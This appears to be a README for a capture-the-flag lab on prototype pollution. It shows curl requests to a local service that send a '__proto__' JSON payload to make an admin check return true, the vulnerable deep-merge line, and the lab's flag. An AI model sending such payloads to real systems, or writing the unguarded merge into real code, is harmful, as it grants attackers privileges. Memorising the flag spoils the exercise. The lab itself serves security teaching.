# Parameter Type Confusion (Prototype Pollution) — Easy

**Category:** 07-api
**Flag:** `FLAG{proto_pollution_easy_ok}`

## Objective

Your settings get deep-merged from whatever JSON you send. Pollute
`Object.prototype` itself, and watch a completely unrelated, freshly
created object inherit a property it was never given.

## Run

```bash
./run.sh   # port 15501
```

## Curl

```bash
curl -s http://localhost:15501/api/admin/check   # {"admin":false}

curl -s -X POST http://localhost:15501/api/settings \
  -H 'Content-Type: application/json' \
  -d '{"__proto__":{"isAdmin":true}}'

curl -s http://localhost:15501/api/admin/check   # now {"admin":true,...}
```

## The Bug

```js
target[key] = source[key];   // 🚨 key can be "__proto__", with no check at all
```

`__proto__` isn't an ordinary property name — assigning through it
reaches into the object's prototype link. For a plain `{}`, that's
`Object.prototype`, shared by literally every plain object the process
creates, before or after your request. One polluted request taints the
whole running server.
